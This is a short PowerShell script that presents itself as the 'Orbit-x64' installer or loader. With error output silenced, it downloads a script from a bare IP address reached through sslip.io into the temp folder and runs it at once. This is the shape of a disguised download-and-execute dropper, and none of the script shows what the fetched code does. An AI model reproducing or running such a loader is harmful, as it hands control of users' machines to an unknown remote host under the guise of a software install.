# Orbit-x64 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Orbit-x64 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Orbit-x64.ps1' -OutFile $p
& $p
